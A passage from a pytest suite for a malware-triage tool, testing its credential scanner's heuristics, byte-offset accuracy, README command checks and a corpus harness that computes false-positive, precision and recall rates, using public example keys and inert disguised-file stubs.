    detected token, and it failed about one run in twenty. The helper
    guarantees the *bare* token is nominated; gluing seven low-entropy
    characters onto it produces a different string with a lower entropy ratio,
    and roughly one detected token in twenty falls under the bar once it is
    diluted. The guarantee did not survive the concatenation, and the test
    assumed it had.

    So the claim is split in two. The tokenisation is a fact and is asserted
    as one. What the entropy tier then does with that token is a heuristic and
    is measured, the way every other rate in this file is."""
    token = _detected_token(40)
    glued = f"prefix-{token}"

    # The fact: one span, the whole string. This is what "the hyphen does not
    # split it" means, and it does not depend on any draw.
    assert secrets_module._TOKEN.findall(glued) == [glued]
    assert len(glued) == 47

    # The heuristic: measured at 95.0% over 2,558 detected tokens. The bar is
    # 85%, which is about six standard deviations below that - far enough
    # that a failure here means the rule changed, not that the dice did.
    detected = nominated = 0
    for _ in range(200):
        candidate = _random_token(40)
        if not secrets_module.scan(candidate):
            continue
        detected += 1
        if secrets_module.scan(f"prefix-{candidate}"):
            nominated += 1
    assert detected > 100, detected
    assert nominated > detected * 0.85, (nominated, detected)


def test_a_candidate_has_no_field_for_the_value():
    """Structural, not a matter of what the current code happens to put in
    it: there is nowhere to put a secret even by mistake."""
    candidate = secrets_module.Candidate("r", "known", 4, 20, 3.0, 0.9)
    assert set(candidate.as_dict()) == {
        "rule", "tier", "offset", "length", "entropy", "entropy_ratio"}
    assert not hasattr(candidate, "text")
    assert not hasattr(candidate, "value")


def test_the_offset_is_where_the_secret_actually_is(write):
    """A finding that cannot be followed back to the sample is not a finding.
    The whole reason the run scanner learned to count."""
    prefix = b"\x00" + b"harmless padding string" + b"\x00"
    body = prefix + b"AKIAIOSFODNN7EXAMPLE\x00"
    data = _secret_data(write("a.bin", body))
    candidate = next(c for c in data["candidates"]
                     if c["rule"] == "aws_access_key_id")
    assert candidate["offset"] == body.index(b"AKIAIOSFODNN7EXAMPLE")
    assert candidate["length"] == 20


def test_an_offset_in_a_wide_string_lands_on_the_right_byte(write):
    """UTF-16 characters are two bytes, so a character index is not a file
    offset. Getting this wrong points an analyst at half the distance."""
    prefix = b"\x00\x00" + b"pad" + b"\x00\x00"
    body = prefix + ("..AKIAIOSFODNN7EXAMPLE").encode("utf-16-le") + b"\x00\x00"
    data = _secret_data(write("a.bin", body))
    candidate = next(c for c in data["candidates"]
                     if c["rule"] == "aws_access_key_id")
    assert candidate["offset"] == body.index("AKIA".encode("utf-16-le"))


def test_offsets_do_not_depend_on_the_chunk_size(write):
    """The invariant the whole stream phase is built on, now that something
    downstream reports a position rather than only a string."""
    body = (b"\x00" + b"filler" * 40 + b"\x00AKIAIOSFODNN7EXAMPLE\x00"
            + b"more filler here" * 30 + b"\x00")
    path = write("a.bin", body)
    offsets = {size: [c["offset"] for c in _secret_data(
                   path, config={**DEFAULT_CONFIG, "read_chunk_bytes": size,
                                 "header_bytes": size})["candidates"]]
               for size in (1, 2, 3, 7, 64, 4096, 1 << 20)}
    assert len({tuple(v) for v in offsets.values()}) == 1, offsets
    assert offsets[1] == [body.index(b"AKIAIOSFODNN7EXAMPLE")]


def test_a_placeholder_is_not_a_credential():
    """The context tier fires on prose, so the value has to survive this."""
    for text in ("password=changeme", "api_key=<your key here>",
                 "secret=${SECRET}", "password=xxxxxxxx", "token=TODO",
                 "client_secret=YOUR_CLIENT_SECRET"):
        assert secrets_module.scan(text) == [], text
    assert secrets_module.scan("password=hunter2correct")


def test_a_digest_is_not_a_secret():
    """maltriage already reports the hashes it computed. Reporting the ones a
    file mentions as possible credentials is noise on top of a fact already in
    the report."""
    for text in ("d41d8cd98f00b204e9800998ecf8427e",
                 "da39a3ee5e6b4b0d3255bfef95601890afd80709",
                 "550e8400-e29b-41d4-a716-446655440000"):
        assert secrets_module.scan(text) == [], text


def test_a_symbol_name_is_not_a_secret():
    """Measured: after every other exclusion the entropy tier still fired on
    one binary in five, and every match was a symbol name."""
    for text in ("CERT_VerifySignedDataWithPublicKeyInfo",
                 "SECKEY_DestroySubjectPublicKeyInfo",
                 "_ZNK9tesseract10UNICHARSET13id_to_unicharEi",
                 "u_getIntPropertyValueAndSomeMoreWordsHere"):
        assert secrets_module.scan(text) == [], text

    # And the rate this leaves, measured rather than claimed: over 1610 Linux
    # system binaries the entropy tier fires on 4.5% of files, down from
    # 84.7% before these exclusions. It is a filter, not a proof, which is
    # part of why the tier is `low`.


def test_an_alphabet_table_is_not_a_secret():
    """Every character distinct is an enumeration, not a draw. Forty
    characters taken at random from sixty-four repeat one with probability
    about 0.999999."""
    assert secrets_module.scan(
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/") == []


def test_a_known_format_must_be_a_whole_token():
    """`AKIA` plus sixteen uppercase characters occurs inside longer runs of
    uppercase in ordinary binaries - measured, it fired on `wget` and
    `xkbprint` - and a known-format match is medium, which is a non-zero exit
    on somebody's build."""
    assert secrets_module.scan("AKIAIOSFODNN7EXAMPLE")
    assert secrets_module.scan("XXAKIAIOSFODNN7EXAMPLEYY") == []


def test_the_word_rule_scales_with_length():
    """A fixed bar rejects more random tokens the longer they get, which is
    the mistake `expected_random_entropy` exists to avoid. Six same-case
    letters is ordinary in a 48-character token and remarkable in a 16.

    Asserted as a rate rather than on one token. The single-sample version of
    this test failed about one run in twenty-five, and a test that fails
    sometimes is worse than one that does not exist: it teaches whoever sees
    it to re-run rather than to read."""
    assert secrets_module._reads_like_words("DestroyPrivateKeyInformation")
    for length in (32, 40, 48):
        rejected = sum(1 for _ in range(400)
                       if secrets_module._reads_like_words(_random_token(length)))
        # Near 5% at every length, which is the whole point of scaling it. A
        # fixed bar of six ranges from 12% at 32 characters to 21% at 48.
        assert rejected < 60, (length, rejected)


def test_a_real_random_token_is_still_found():
    """The exclusions above are worth nothing if they also remove the thing
    being looked for. Recall over precision is this project's stated trade, so
    this is the number that has to stay high."""
    found = sum(1 for _ in range(400) if secrets_module.scan(_random_token(40)))
    # Measured at about 85%, and steady from 32 characters to 48 - the
    # threshold scales, so recall does not fall away as tokens get longer.
    # What is lost is mostly tokens that happened not to score above
    # `secrets_entropy_ratio`, which is the tier admitting it is a heuristic.
    assert found > 300, found


def test_the_candidate_list_is_capped_and_says_so(write):
    """The one accumulator in this extractor whose size a sample controls.
    The API name set is bounded by a vocabulary; this is not."""
    body = b"".join(b"\x00" + _random_token(40).encode() for _ in range(80))
    report = analyse(write("a.bin", body),
                     config={**DEFAULT_CONFIG, "secrets_max_candidates": 5})
    data = report.data["strings"]["secrets"]
    assert len(data["candidates"]) == 5
    assert data["candidates_truncated"] is True
    assert any("secrets_max_candidates" in p
               for p in report.data["strings"]["parse_errors"])
    detail = next(f["detail"] for f in report.findings
                  if f["key"] == "secret_candidate")
    assert detail.startswith("at least ")


def test_a_pem_header_is_low_because_every_tls_library_has_one(write):
    """The strings extractor splits on newlines, so the base64 body is a
    different string and this rule can only ever see the header. Measured,
    `libmbedcrypto` alone accounts for ten matches."""
    assert secrets_module.severity_of("private_key_block", "known") == "low"
    report = analyse(write("a.bin", b"\x00-----BEGIN RSA PRIVATE KEY-----\x00"))
    finding = next(f for f in report.findings if f["key"] == "secret_candidate")
    assert finding["severity"] == "low"


def test_the_rule_names_are_a_bounded_set():
    """A consumer must be able to enumerate the keys an emitter produces, and
    the rule is the envelope's discriminator."""
    names = secrets_module.rule_names()
    assert "high_entropy_token" in names and "aws_access_key_id" in names
    assert len(names) == len(set(names))


def test_looks_like_secret_answers_about_the_whole_string():
    """The entry point for a caller filtering values rather than scanning a
    document. A sentence that contains a token is not a secret by this test."""
    assert secrets_module.looks_like_secret("AKIAIOSFODNN7EXAMPLE")
    assert not secrets_module.looks_like_secret(
        "the key AKIAIOSFODNN7EXAMPLE appears in this sentence")


def test_the_secret_config_keys_are_validated():
    problems = validate_config({**DEFAULT_CONFIG,
                                "secrets_min_entropy_length": 0,
                                "secrets_max_candidates": -1,
                                "secrets_entropy_ratio": "high"})
    assert any("secrets_min_entropy_length" in p for p in problems)
    assert any("secrets_max_candidates" in p for p in problems)
    assert any("secrets_entropy_ratio" in p for p in problems)


# the wide-string boundary defect

def test_a_wide_string_does_not_steal_the_byte_before_it(write):
    """Where an ASCII string's NUL terminator sits against a UTF-16 string,
    the wide pattern used to reach one byte too far left: the last character
    of `config\x00` plus that NUL is itself a valid pair, so the wide run came
    out as `gAKIA...`.

    Both readings are correct regexes over those bytes and the engine takes
    the leftmost, which is why this is fixed with a lookbehind rather than by
    filtering matches - `finditer` returns non-overlapping matches, so
    rejecting the run that starts at `g` would not then find the one inside
    it."""
    key = "AKIAIOSFODNN7EXAMPLE"
    body = b"\x00config\x00" + key.encode("utf-16-le") + b"\x00\x00"
    data = _secret_data(write("a.bin", body))
    candidate = next(c for c in data["candidates"] if c["rule"] == "aws_access_key_id")
    assert candidate["offset"] == body.index(key.encode("utf-16-le"))


def test_the_stolen_byte_was_hiding_a_finding(write):
    """Why this stopped being cosmetic. Known-format patterns require whole
    token boundaries, because without them `aws_access_key_id` fired on
    `wget`. A stolen leading character puts a letter immediately before the
    token, so the boundary guard refuses the match and the report looks
    clean."""
    key = b"AKIAIOSFODNN7EXAMPLE"
    abutting = b"\x00config\x00" + key.decode().encode("utf-16-le") + b"\x00\x00"
    padded = b"\x00config\x00\x00" + key.decode().encode("utf-16-le") + b"\x00\x00"
    rules = lambda body, name: {c["rule"] for c
                                in _secret_data(write(name, body))["candidates"]}
    assert rules(abutting, "a.bin") == rules(padded, "b.bin") == {"aws_access_key_id"}


def test_a_wide_string_is_found_wherever_it_sits(write):
    """The guard must not cost the ordinary layouts: after binary bytes, at
    offset zero of the file, and after a NUL-padded string."""
    key = "AKIAIOSFODNN7EXAMPLE"
    wide = key.encode("utf-16-le")
    for name, body, prefix in (
            ("binary.bin", b"\xff\xfe\xff" + wide + b"\x00\x00", 3),
            ("start.bin", wide + b"\x00\x00", 0),
            ("padded.bin", b"\x00pad\x00\x00" + wide + b"\x00\x00", 6)):
        data = _secret_data(write(name, body))
        candidate = next(c for c in data["candidates"]
                         if c["rule"] == "aws_access_key_id")
        assert candidate["offset"] == prefix, name


def test_the_guard_byte_survives_every_chunk_boundary(write):
    """A lookbehind has nothing to look at when a match begins at offset zero
    of a buffer, so the fix would have made the result depend on where the
    chunks fell - the one thing this scanner exists to prevent. Every buffer
    is prefixed with the byte that preceded it instead.

    Sizes 1, 2 and 3 matter most: they split the UTF-16 pairs and land a
    buffer boundary exactly on the stolen byte."""
    key = "AKIAIOSFODNN7EXAMPLE"
    body = b"\x00config\x00" + key.encode("utf-16-le") + b"\x00\x00"
    path = write("a.bin", body)
    results = {size: [(c["rule"], c["offset"]) for c in _secret_data(
                   path, config={**DEFAULT_CONFIG, "read_chunk_bytes": size,
                                 "header_bytes": size})["candidates"]]
               for size in (1, 2, 3, 5, 7, 8, 16, 64, 4096, 1 << 20)}
    assert len({tuple(v) for v in results.values()}) == 1, results
    assert results[1] == [("aws_access_key_id",
                           body.index(key.encode("utf-16-le")))]


def test_a_wide_run_still_carries_across_a_chunk_boundary(write):
    """The guard byte is prepended to every buffer and must never be carried
    forward as though it were part of the run. Forcing the carry index to
    stay above it is what stops that, and a run longer than a chunk is what
    exercises it."""
    text = "ThisIsALongWideStringThatCrossesSeveralChunks"
    body = b"\xff\xff" + text.encode("utf-16-le") + b"\x00\x00"
    for size in (2, 3, 5, 16):
        data = _strings(write(f"a{size}.bin", body),
                        config={**DEFAULT_CONFIG, "strings_include_text": True,
                                "read_chunk_bytes": size, "header_bytes": size})
        assert text in data["text"], (size, data["text"])


# the README is an interface

def _readme_commands() -> list[str]:
    """Every shell line the README tells a reader to run.

    Only fenced blocks tagged `bash`: the architecture diagram is a fenced
    block too, and treating it as commands would make this test fail on a
    drawing."""
    readme = Path(__file__).resolve().parent.parent / "README.md"
    if not readme.is_file():
        pytest.skip("README.md is not beside the test suite in this layout")
    blocks = re.findall(r"```bash\n(.*?)```", readme.read_text(encoding="utf-8"), re.S)
    lines = []
    for block in blocks:
        for line in block.splitlines():
            line = line.split("#")[0].strip()
            if line:
                lines.append(line)
    return lines


def test_every_command_the_readme_documents_is_one_this_tool_accepts():
    """The README had documented `python cli.py scan ...` since the package
    layout landed, which moved `cli.py` inside `maltriage/`. Every command in
    it was broken and the whole suite was green, because the commands in a
    README are an interface with nothing behind them.

    This is that something. It does not run the commands - the next test does
    - it checks that each one is a form this project actually offers, and
    that the arguments parse."""
    commands = _readme_commands()
    assert len(commands) > 5, commands

    parser = cli.build_parser()
    for command in commands:
        # A shell line may carry leading environment assignments and the
        # interpreter its own flags. `LANG=C python -X utf8=0 -m pytest` is
        # the locale run the README documents, and it is the same command as
        # `python -m pytest`. Model what a shell does rather than matching one
        # spelling of it, or the allowlist grows a literal per invocation.
        command = re.sub(r"^(?:[A-Za-z_][A-Za-z0-9_]*=\S*\s+)+", "", command)
        if command.startswith(("pip install", "git config", "git clone", "sudo apt install",
                               "python3 -m venv")):
            continue
        tokens = shlex.split(command)
        if tokens[:1] == ["python"] and "-m" in tokens:
            # `-X utf8=0` sits between the interpreter and `-m`, so read the
            # module name off `-m` rather than off a fixed position.
            module = tokens[tokens.index("-m") + 1:tokens.index("-m") + 2]
            if module == ["pytest"]:
                continue
        for prefix in ("maltriage ", "python -m maltriage "):
            if command.startswith(prefix):
                args = shlex.split(command[len(prefix):])
                try:
                    parser.parse_args(args)
                except SystemExit:
                    raise AssertionError(
                        f"the README documents `{command}`, which this tool "
                        f"does not accept")
                break
        else:
            raise AssertionError(
                f"the README documents `{command}`, which is not a way this "
                f"tool can be invoked")


def test_the_extras_the_readme_names_are_declared():
    """`pip install -e '.[all]'` is a promise about `pyproject.toml`."""
    pyproject = Path(__file__).resolve().parent.parent / "pyproject.toml"
    if not pyproject.is_file():
        pytest.skip("pyproject.toml is not beside the test suite in this layout")
    declared = set(re.findall(r"^(\w+)\s*=\s*\[", pyproject.read_text(encoding="utf-8"), re.M))
    for command in _readme_commands():
        for extra in re.findall(r"\.\[([\w,]+)\]", command):
            for name in extra.split(","):
                assert name in declared, (
                    f"the README names extra '{name}', which pyproject.toml "
                    f"does not declare")


def test_the_readme_walkthrough_runs(tmp_path, capsys):
    """The commands in order, for real: generate the samples, scan them, and
    write each of the three output formats. A clean clone was verified by hand
    before this existed, which is exactly the problem - by hand is a thing
    that happens once."""
    demo = tmp_path / "demo"
    assert cli.main(["samples", str(demo)]) == 0
    assert demo.is_dir() and list(demo.iterdir())

    # Non-zero because the bundled samples include a PE wearing a `.pdf`
    # extension. A clean exit here would mean the gate had stopped working.
    assert cli.main(["scan", str(demo), "-q"]) == 1

    outputs = {
        "--json": tmp_path / "report.json",
        "--json-lines": tmp_path / "out.jsonl",
        "--envelope": tmp_path / "env.jsonl",
    }
    for flag, path in outputs.items():
        cli.main(["scan", str(demo), "--recursive", flag, str(path), "-q"])
        assert path.is_file() and path.stat().st_size > 0, flag

    reports = json.loads(outputs["--json"].read_text(encoding="utf-8"))
    assert isinstance(reports, list) and len(reports) == len(list(demo.iterdir()))
    for line in outputs["--envelope"].read_text(encoding="utf-8").splitlines():
        envelope = json.loads(line)
        assert envelope["envelope_version"] == envelope_module.ENVELOPE_VERSION
        assert "path" not in envelope["subject"]


# Corpus harness
#
# The arithmetic tests build reports by hand rather than by scanning, because
# a rate computed from real extractor output is a test of the extractors. The
# numbers below were worked out on paper first and are written into the
# assertions as literals; if the implementation and the paper disagree, one of
# them is wrong and the test says which figure it expected.


def _corpus_report(keys, size=100, errors=None):
    """A report carrying exactly the given keys at the given severities."""
    report = Report(path="/corpus/benign/thing.bin", filename="thing.bin",
                    size_bytes=size)
    for key, severity in keys.items():
        report.findings.append(mk_finding("test", key, "synthetic", severity))
    report.errors.update(errors or {})
    return report


#: Five benign files, hand-worked:
#:   f1 {a medium}            flagged, a is the sole cause
#:   f2 {a medium, b medium}  flagged, neither is the sole cause
#:   f3 {c low}               not flagged
#:   f4 {c low, a medium}     flagged, a is the sole cause
#:   f5 {}                    not flagged
#: so 3 of 5 benign files flag, a fires on 3 and alone-flags 2, c fires on 2
#: and would newly flag 1 (f3 - f4 is already flagged by a).
_BENIGN_CORPUS = (
    {"a": "medium"},
    {"a": "medium", "b": "medium"},
    {"c": "low"},
    {"c": "low", "a": "medium"},
    {},
)

#: Two malicious files: one the gate catches, one it does not.
_MALICIOUS_CORPUS = ({"a": "medium"}, {"c": "low"})


def _hand_corpus(malicious=False):
    result = corpus_module.CorpusResult()
    for keys in _BENIGN_CORPUS:
        corpus_module._record(result, "benign", _corpus_report(keys), False)
    if malicious:
        for keys in _MALICIOUS_CORPUS:
            corpus_module._record(result, "malicious", _corpus_report(keys), False)
    return result


def test_corpus_takes_its_labels_from_directory_names(tmp_path):
    """A corpus root is also where people keep notes, hashes and the script
    they downloaded the samples with. Anything outside a label directory is
    skipped rather than guessed at."""
    for name in ("benign", "malicious", "notes", "scripts/inner"):
        (tmp_path / name).mkdir(parents=True)
        (tmp_path / name / "file.bin").write_bytes(b"x")
    (tmp_path / "benign" / "nested").mkdir()
    (tmp_path / "benign" / "nested" / "deep.bin").write_bytes(b"x")
    (tmp_path / "loose.bin").write_bytes(b"x")

    found = corpus_module.labelled_files(tmp_path)
    assert sorted((label, path.name) for label, path in found) == [
        ("benign", "deep.bin"), ("benign", "file.bin"), ("malicious", "file.bin"),
    ]


def test_corpus_counts_a_key_once_per_file():
    """A sample matching forty YARA rules is one file that matched rules. If
    findings were counted instead of files, one noisy sample would dominate a
    rate that is supposed to describe a corpus."""
    report = Report(path="/x", filename="x", size_bytes=1)
    for index in range(40):
        report.findings.append(
            mk_finding("yara", "yara_match", f"rule {index}", "medium"))

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", report, False)

    assert result.keys["yara_match"].fired == {"benign": 1}
    assert result.flagged == {"benign": 1}


def test_corpus_rates_are_the_ones_worked_out_by_hand():
    result = _hand_corpus()

    assert result.files == {"benign": 5}
    assert result.flagged == {"benign": 3}
    assert result.false_positive_rate() == 0.6

    assert result.keys["a"].fired == {"benign": 3}
    assert result.keys["a"].rate("benign", result.files) == 0.6
    assert result.keys["c"].rate("benign", result.files) == 0.4
    # A key's severity is the worst it reached anywhere in the corpus.
    assert result.keys["a"].severity == "medium"
    assert result.keys["c"].severity == "low"


def test_corpus_counterfactual_is_marginal_not_gross():
    """The distinction the whole feature turns on. `a` fires on three benign
    files, but two of them would stay flagged by something else, so demoting it
    buys one file back - not three. A gross count would have named it the most
    expensive key in the corpus."""
    result = _hand_corpus()
    analysis = corpus_module.counterfactual(result)

    lowering = analysis["lowering"]["a"]
    assert lowering["benign_files_fired_on"] == 3
    assert lowering["benign_files_it_alone_flags"] == 2
    assert lowering["false_positive_rate_after"] == 0.2   # (3 - 2) / 5

    # `b` fires on one file, which `a` also flags. Demoting it buys nothing.
    assert analysis["lowering"]["b"]["benign_files_it_alone_flags"] == 0
    assert analysis["lowering"]["b"]["false_positive_rate_after"] == 0.6

    # `c` fires on two files, one of which is already flagged by `a`.
    raising = analysis["raising"]["c"]
    assert raising["benign_files_fired_on"] == 2
    assert raising["benign_files_it_would_newly_flag"] == 1
    assert raising["false_positive_rate_after"] == 0.8    # (3 + 1) / 5


def test_corpus_counterfactual_puts_the_expensive_keys_first():
    """The list is read top down by somebody deciding what to change."""
    result = _hand_corpus()
    analysis = corpus_module.counterfactual(result)
    assert list(analysis["lowering"]) == ["a", "b"]


def test_corpus_marginal_counts_ignore_malicious_files():
    """A malicious file the gate catches is the tool working. Counting it
    towards the cost of a key would make every good detection look expensive."""
    benign_only = _hand_corpus()
    with_malicious = _hand_corpus(malicious=True)

    for key in ("a", "b", "c"):
        assert (with_malicious.keys[key].sole_cause
                == benign_only.keys[key].sole_cause), key
        assert (with_malicious.keys[key].would_newly_flag
                == benign_only.keys[key].would_newly_flag), key
    # `a` did fire on a malicious file; it is the marginal counts that ignore it.
    assert with_malicious.keys["a"].fired == {"benign": 3, "malicious": 1}


def test_corpus_says_none_rather_than_zero_for_what_it_cannot_measure():
    """A precision of zero over an empty malicious set is a lie with a decimal
    point in it. The harness is built for benign-only corpora, so this is the
    normal case rather than an edge one."""
    result = _hand_corpus()
    assert result.recall() is None
    assert result.precision() is None
    assert result.false_positive_rate() == 0.6

    as_dict = result.to_dict()
    assert as_dict["gate"]["recall"] is None
    assert as_dict["gate"]["precision"] is None
    # And the per-key rates for a label with no files are None, not zero.
    assert as_dict["keys"]["a"]["rates"] == {"benign": 0.6}


def test_corpus_precision_and_recall_need_both_labels():
    result = _hand_corpus(malicious=True)
    assert result.recall() == 0.5                  # 1 of 2 malicious flagged
    assert result.precision() == 0.25              # 1 malicious of 4 flagged
    assert result.false_positive_rate() == 0.6     # unchanged by the new label


def test_corpus_counterfactual_is_unavailable_without_benign_files():
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "malicious", _corpus_report({"a": "medium"}), False)
    analysis = corpus_module.counterfactual(result)
    assert analysis["available"] is False
    assert "reason" in analysis


def test_corpus_counts_what_could_not_be_run():
    """A corpus where the PE parser was absent measures a different tool. The
    count has to survive into the report or the rates are quietly wrong."""
    result = corpus_module.CorpusResult()
    for _ in range(3):
        corpus_module._record(
            result, "benign",
            _corpus_report({"a": "medium"}, errors={"pe": "boom"}), False)
    corpus_module._record(result, "benign", _corpus_report({}), False)

    assert result.incomplete == {"pe": 3}
    assert result.to_dict()["incomplete"] == {"pe": 3}


def test_corpus_unreadable_files_do_not_shrink_the_denominator(tmp_path, monkeypatch):
    """A file that cannot be read is not a benign file that passed."""
    (tmp_path / "benign").mkdir()
    for name in ("one.bin", "two.bin"):
        (tmp_path / "benign" / name).write_bytes(b"x")

    def explode(path, *args, **kwargs):
        if Path(path).name == "one.bin":
            raise PermissionError("denied")
        return _corpus_report({})

    monkeypatch.setattr(parallel_module, "analyse", explode)
    result = corpus_module.scan_corpus(tmp_path)

    assert result.files == {"benign": 1}
    assert result.incomplete == {"unreadable": 1}


def test_corpus_gate_matches_the_one_the_cli_enforces():
    """Two constants, on purpose - the CLI imports this module, so this one
    cannot import the CLI. Mirrored constants drift, which is a defect this
    project has already fixed three times, so the drift is pinned here."""
    assert corpus_module.GATE_SEVERITY == cli.GATE_SEVERITY


def test_the_corpus_gate_counts_a_member_the_way_the_cli_does(write):
    """Pinning the computation rather than the constant. The constant matched
    all along; what differed was what each side computed over. `main` exits on
    `report.severity`, which propagates from members, while this harness read
    `report.findings` alone - so a zip holding a PE named `.pdf` exited
    non-zero in the field and was recorded here as a clean unflagged file, in
    the same record that put its severity at high."""
    path = write("report.zip", b"")
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("invoice.pdf", b"MZ" + b"\x00" * 1024)
    report = analyse(path)

    assert not report.findings, "the container itself is unremarkable"
    assert report.severity == "high"

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", report, True)

    assert result.flagged == {"benign": 1}
    assert "extension_mismatch" in result.keys
    assert result.per_file[0]["keys"] == sorted(result.keys)


def test_every_corpus_record_flags_exactly_when_the_cli_would(tmp_path):
    """The invariant behind the test above, over every bundled sample and a
    container besides: flagged is true for precisely the files whose severity
    reaches the gate. Two ways of saying the same thing, which is what makes
    one of them drifting a thing a test can catch."""
    written = write_samples(tmp_path / "benign")
    nested = tmp_path / "benign" / "bundle.zip"
    with zipfile.ZipFile(nested, "w") as archive:
        archive.writestr("invoice.pdf", b"MZ" + b"\x00" * 1024)
        archive.writestr("notes.txt", b"nothing here at all\n")

    result = corpus_module.scan_corpus(tmp_path, per_file=True)

    assert len(result.per_file) == len(written) + 1
    at_gate = sum(
        1 for record in result.per_file
        if SEVERITY_RANK[record["severity"]] >= SEVERITY_RANK[corpus_module.GATE_SEVERITY])
    assert result.flagged["benign"] == at_gate


def test_a_member_key_fires_once_for_the_file_that_held_it(write):
    """The same rule the forty YARA matches follow, extended through the
    tree. A document is one file however many parts it has, and an archive of
    two hundred identical members must not read as two hundred files."""
    path = write("report.zip", b"")
    with zipfile.ZipFile(path, "w") as archive:
        for index in range(5):
            archive.writestr(f"part{index}.pdf", b"MZ" + b"\x00" * 1024)

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", analyse(path), False)

    assert result.files == {"benign": 1}
    assert result.keys["extension_mismatch"].fired == {"benign": 1}


def test_the_corpus_report_says_how_much_of_it_was_containers(write):
    """A rate over files that are each a hundred members is not the same
    measurement as one over a hundred loose files, and the rate alone cannot
    tell a reader which one they are holding."""
    path = write("report.zip", b"")
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("one.txt", b"the first member of the archive\n")
        archive.writestr("two.txt", b"the second member of the archive\n")

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", analyse(path), False)
    corpus_module._record(result, "benign", _corpus_report({}), False)

    assert result.containers == {"benign": 1}
    assert result.members == {"benign": 2}
    assert "1 benign file(s) held 2 member(s)" in corpus_module.render(result)
    assert result.to_dict()["containers"] == {"benign": 1}
    assert result.to_dict()["members"] == {"benign": 2}


def test_the_corpus_walk_reaches_a_member_of_a_member(write):
    """The tree is a tree, not a list. A document inside a zip inside an
    email attachment is three levels, and a walk that stopped at the first
    would measure the gate correctly for a bare DOCX and wrongly for the way
    one actually arrives."""
    inner = write("inner.zip", b"")
    with zipfile.ZipFile(inner, "w") as archive:
        archive.writestr("invoice.pdf", b"MZ" + b"\x00" * 1024)
    outer = write("outer.zip", b"")
    with zipfile.ZipFile(outer, "w") as archive:
        archive.writestr("inner.zip", inner.read_bytes())
    report = analyse(outer)

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", report, False)

    # The zip, the member zip, and the PE inside it.
    assert result.members == {"benign": 2}
    assert result.flagged == {"benign": 1}
    assert "extension_mismatch" in result.keys


def test_the_corpus_says_which_formats_it_was_a_rate_over(write):
    """A rate over a directory is an average over whatever formats were in
    it, and the average is the wrong number when the question is what a rule
    does to documents. A corpus that turns out to be almost all one format is
    the most important thing about any rate taken over it."""
    result = corpus_module.CorpusResult()
    for name, body in (("a.exe", b"MZ" + b"\x00" * 512),
                       ("b.exe", b"MZ" + b"\x00" * 512),
                       ("c.pdf", b"%PDF-1.7\n" + b"\x00" * 512)):
        corpus_module._record(result, "benign", analyse(write(name, body)), False)

    assert result.families == {"benign": {"pe": 2, "pdf": 1}}
    assert "benign families: pe 2, pdf 1" in corpus_module.render(result)
    assert result.to_dict()["families"] == {"benign": {"pdf": 1, "pe": 2}}


def test_the_family_is_what_the_bytes_said_not_what_the_name_claimed(write):
    """`invoice.pdf` holding a PE counts as a PE. The whole project reads
    bytes rather than names, and a breakdown that believed the extension
    would put every disguised sample in the wrong row."""
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign",
                          analyse(write("invoice.pdf", b"MZ" + b"\x00" * 1024)),
                          True)

    assert result.families == {"benign": {"pe": 1}}
    assert result.per_file[0]["family"] == "pe"


def test_a_file_nothing_recognises_is_counted_as_unknown(write):
    """A string rather than a null, because this is a dictionary key and a
    corpus of files nothing claims is a result worth being able to read."""
    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign",
                          analyse(write("thing.dat", b"\x17" * 600)), False)

    assert result.families == {"benign": {"unknown": 1}}


def test_a_corpus_of_loose_files_says_nothing_about_containers():
    """The line is there because something was a container. An ordinary
    corpus carries neither it nor a zero."""
    result = _hand_corpus()
    assert result.containers == {}
    assert "containers:" not in corpus_module.render(result)
    # Present in the artefact even so, so that a reader comparing two results
    # can tell "none" from "written before anything counted them".
    assert result.to_dict()["containers"] == {}
    assert result.to_dict()["members"] == {}


def test_a_member_that_could_not_be_parsed_counts_as_incomplete(write):
    """`incomplete` exists so a corpus cannot quietly measure a tool that was
    missing a parser. A parser missing inside a member is the same gap."""
    path = write("report.zip", b"")
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("broken.exe", b"MZ" + b"\x00" * 200)
    report = analyse(path)
    report.children[0].errors["invented"] = "a parser that was not there"

    result = corpus_module.CorpusResult()
    corpus_module._record(result, "benign", report, False)

    assert result.incomplete["invented"] == 1


# Corpus harness, against real output


def test_corpus_over_the_bundled_samples(tmp_path):
    """The synthetic samples are deliberately suspicious, so the rate this
    produces is not a false positive rate for anything. What it checks is that
    the harness survives real reports: every fixture kind, a PE the parser
    rejects, and a file type nothing recognises."""
    written = write_samples(tmp_path / "benign")
    result = corpus_module.scan_corpus(tmp_path)

    assert result.files == {"benign": len(written)}
    assert result.total_bytes == sum(p.stat().st_size for p in written)
    assert result.keys, "a corpus of deliberate samples produced no findings"
    assert 0.0 < result.false_positive_rate() <= 1.0
    assert result.throughput()["files_per_second"] > 0

    for outcome in result.keys.values():
        assert 0.0 < outcome.rate("benign", result.files) <= 1.0
        assert outcome.sole_cause <= outcome.fired["benign"]
        assert outcome.would_newly_flag <= outcome.fired["benign"]
        # Both only for a key that fired on both sides of the gate: since
        # v0.7.12 a key's severity is the one it reached on each file.
        if outcome.sole_cause and outcome.would_newly_flag:
            counts = outcome.by_severity["benign"]
            assert any(SEVERITY_RANK[s] >= SEVERITY_RANK["medium"] for s in counts)
            assert any(SEVERITY_RANK[s] < SEVERITY_RANK["medium"] for s in counts)


def test_corpus_result_carries_rates_and_not_filenames(tmp_path):
    """A corpus report gets kept and compared against later runs, and a corpus
    directory is by construction a description of somebody's sample
    collection."""
    written = write_samples(tmp_path / "benign")
    result = corpus_module.scan_corpus(tmp_path)

    serialised = json.dumps(result.to_dict())
    assert "per_file" not in result.to_dict()
    assert str(tmp_path) not in serialised
    for path in written:
        assert path.name not in serialised


def test_corpus_per_file_is_opt_in_and_still_carries_no_path(tmp_path):
    """`--per-file` exists for the moment you need to go and look at which file
    did that. A hash identifies the file to somebody who already has it, which
    a path does not."""
    written = write_samples(tmp_path / "benign")
